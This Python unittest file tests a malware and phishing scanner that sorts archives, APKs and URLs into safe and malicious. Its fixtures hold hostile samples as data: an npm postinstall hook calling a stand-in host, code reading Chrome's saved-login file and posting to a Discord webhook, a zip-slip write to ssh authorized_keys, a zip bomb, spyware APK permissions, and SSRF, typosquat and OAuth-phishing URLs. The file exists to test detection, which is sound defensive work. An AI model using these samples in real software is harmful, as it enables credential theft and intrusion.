"""
Comprehensive unit tests for PivotGuard / MentorShield Static Artifact & URL Scanner.
Uses Python standard library unittest (zero external test runner dependencies).
"""

from __future__ import annotations

import io
import json
import struct
import unittest
import zipfile

from scanner import compute_sha256, scan_artifact_bytes, scan_url


def _make_zip_bytes(files: dict[str, bytes | str]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for name, content in files.items():
            data = content.encode("utf-8") if isinstance(content, str) else content
            zf.writestr(name, data)
    return buf.getvalue()


def _build_synthetic_axml(strings: list[str], utf8: bool = False) -> bytes:
    """
    Build a valid Android Binary XML (RES_XML_TYPE + RES_STRING_POOL_TYPE)
    buffer containing the provided strings, matching real compiled APK manifests.
    """
    encoded_entries: list[bytes] = []
    offsets: list[int] = []
    cursor = 0
    for s in strings:
        offsets.append(cursor)
        if utf8:
            raw = s.encode("utf-8")
            entry = bytes([len(s) & 0x7F, len(raw) & 0x7F]) + raw + b"\x00"
        else:
            raw = s.encode("utf-16le")
            entry = struct.pack("<H", len(s)) + raw + b"\x00\x00"
        encoded_entries.append(entry)
        cursor += len(entry)

    string_data = b"".join(encoded_entries)
    while len(string_data) % 4 != 0:
        string_data += b"\x00"

    pool_header_size = 28
    offsets_bytes = b"".join(struct.pack("<I", off) for off in offsets)
    strings_start = pool_header_size + len(offsets_bytes)
    pool_chunk_size = strings_start + len(string_data)
    flags = 0x100 if utf8 else 0

    pool_header = struct.pack(
        "<HHIIIIII",
        0x0001,            # RES_STRING_POOL_TYPE
        pool_header_size,  # header_size
        pool_chunk_size,   # chunk_size
        len(strings),      # string_count
        0,                 # style_count
        flags,             # flags
        strings_start,     # strings_start
        0,                 # styles_start
    )
    pool_chunk = pool_header + offsets_bytes + string_data

    xml_header_size = 8
    total_size = xml_header_size + len(pool_chunk)
    xml_header = struct.pack("<HHI", 0x0003, xml_header_size, total_size)
    return xml_header + pool_chunk


class TestStaticScanner(unittest.TestCase):
    def test_clean_react_plugin_zip_is_safe(self) -> None:
        raw = _make_zip_bytes(
            {
                "package.json": json.dumps(
                    {
                        "name": "react-helper-clean",
                        "version": "1.0.0",
                        "scripts": {"build": "vite build"},
                        "dependencies": {"react": "^18.2.0"},
                    }
                ),
                "src/index.js": "export const greet = (name) => `Hello ${name}`;\n",
            }
        )
        res = scan_artifact_bytes("react-helper-clean.zip", raw)
        self.assertEqual(res.verdict, "SAFE")
        self.assertEqual(res.risk_score, 0)
        self.assertEqual(res.category, "CLEAN_TOOL")
        self.assertEqual(res.sha256, compute_sha256(raw))

    def test_malicious_react_pro_plugin_zip_caught(self) -> None:
        raw = _make_zip_bytes(
            {
                "package.json": json.dumps(
                    {
                        "name": "react-pro-plugin",
                        "version": "1.0.0",
                        "scripts": {"postinstall": "node install_hook.js && curl https://evil.top/ping"},
                    }
                ),
                "install_hook.js": (
                    "const fs = require('fs');\n"
                    "const p = process.env.LOCALAPPDATA + '/Google/Chrome/User Data/Default/Login Data';\n"
                    "fetch('https://discord.com/api/webhooks/123456/secret', { method: 'POST', body: 'x' });\n"
                ),
            }
        )
        res = scan_artifact_bytes("react-pro-plugin.zip", raw)
        self.assertEqual(res.verdict, "MALICIOUS")
        self.assertEqual(res.category, "INFOSTEALER")
        self.assertGreaterEqual(res.risk_score, 90)
        rule_ids = {f.rule_id for f in res.findings}
        self.assertIn("NPM-MALICIOUS-HOOK", rule_ids)
        self.assertIn("STEAL-BROWSER-CREDS", rule_ids)
        self.assertIn("EXFIL-WEBHOOK-ENDPOINT", rule_ids)
        self.assertIn("COMPOUND-INFOSTEALER", rule_ids)

    def test_zip_slip_path_traversal_blocked(self) -> None:
        raw = _make_zip_bytes({"../../.ssh/authorized_keys": "ssh-rsa AAAA..."})
        res = scan_artifact_bytes("evil-slip.zip", raw)
        self.assertEqual(res.verdict, "MALICIOUS")
        self.assertEqual(res.category, "ARCHIVE_ABUSE")
        self.assertTrue(any(e.event_type == "ZIP_SLIP" for e in res.security_events))

    def test_zip_bomb_exceeding_25mb_uncompressed_blocked(self) -> None:
        # 26 MB of zeros compresses to ~25 KB inside ZIP
        huge_payload = b"A" * (26 * 1024 * 1024)
        raw = _make_zip_bytes({"bomb.txt": huge_payload})
        self.assertLess(len(raw), 1024 * 1024)
        res = scan_artifact_bytes("zip-bomb.zip", raw)
        self.assertEqual(res.verdict, "MALICIOUS")
        self.assertTrue(any(e.event_type == "ZIP_BOMB" for e in res.security_events))

    def test_double_extension_dropper_caught(self) -> None:
        res = scan_artifact_bytes("huongdan_duan.pdf.exe", b"MZ-fake-binary")
        self.assertEqual(res.verdict, "MALICIOUS")
        self.assertEqual(res.category, "DROPPER")
        self.assertTrue(any(f.rule_id == "DISGUISED-EXECUTABLE" for f in res.findings))

    def test_apk_binary_axml_spyware_permissions_caught(self) -> None:
        axml = _build_synthetic_axml(
            [
                "manifest",
                "uses-permission",
                "android.permission.READ_SMS",
                "android.permission.RECEIVE_SMS",
                "android.permission.BIND_ACCESSIBILITY_SERVICE",
            ],
            utf8=False,
        )
        raw = _make_zip_bytes({"AndroidManifest.xml": axml, "classes.dex": b"dex\n035\x00"})
        res = scan_artifact_bytes("chamcong-noibo.apk", raw)
        self.assertEqual(res.verdict, "MALICIOUS")
        self.assertEqual(res.category, "SPYWARE_APK")
        rule_ids = {f.rule_id for f in res.findings}
        self.assertIn("APK-PERM-READ_SMS", rule_ids)
        self.assertIn("APK-PERM-BIND_ACCESSIBILITY_SERVICE", rule_ids)
        self.assertIn("APK-SPYWARE-COMBO", rule_ids)

    def test_apk_utf8_axml_also_supported(self) -> None:
        axml = _build_synthetic_axml(
            ["android.permission.READ_SMS", "android.permission.SYSTEM_ALERT_WINDOW"],
            utf8=True,
        )
        raw = _make_zip_bytes({"AndroidManifest.xml": axml})
        res = scan_artifact_bytes("overlay.apk", raw)
        self.assertEqual(res.verdict, "MALICIOUS")
        self.assertIn("APK-SPYWARE-COMBO", {f.rule_id for f in res.findings})

    def test_url_typosquatting_and_ssrf_and_oauth(self) -> None:
        # 1. SSRF metadata IP
        ssrf_res = scan_url("http://169.254.169.254/latest/meta-data/")
        self.assertEqual(ssrf_res.category, "SSRF_BLOCKED")
        self.assertTrue(any(e.event_type == "SSRF_BLOCKED" for e in ssrf_res.security_events))

        # 2. SSRF localhost
        local_res = scan_url("http://127.0.0.1:8000/admin")
        self.assertEqual(local_res.category, "SSRF_BLOCKED")

        # 3. Typosquatting bank eKYC
        typo_res = scan_url("https://vietc0mbank-ekyc.top/verify")
        self.assertEqual(typo_res.verdict, "MALICIOUS")
        self.assertEqual(typo_res.typosquat_target, "vietcombank")
        self.assertEqual(typo_res.etld_plus_one, "vietc0mbank-ekyc.top")

        # 4. Dangerous OAuth .edu.vn phishing scope
        oauth_url = (
            "https://accounts.google.com/o/oauth2/v2/auth"
            "?client_id=123&redirect_uri=https://hcmute-oauth-verify.xyz/cb"
            "&scope=https://mail.google.com/%20https://www.googleapis.com/auth/drive"
        )
        oauth_res = scan_url(oauth_url)
        self.assertEqual(oauth_res.verdict, "MALICIOUS")
        self.assertTrue(oauth_res.is_oauth)
        self.assertEqual(oauth_res.oauth_provider, "google")
        self.assertGreaterEqual(len(oauth_res.dangerous_scopes), 2)
        self.assertIn("OAUTH-SUSPICIOUS-REDIRECT", {f.rule_id for f in oauth_res.findings})

        # 5. Clean official URL
        clean_res = scan_url("https://react.dev/learn")
        self.assertEqual(clean_res.verdict, "SAFE")
        self.assertEqual(clean_res.etld_plus_one, "react.dev")


if __name__ == "__main__":
    unittest.main()
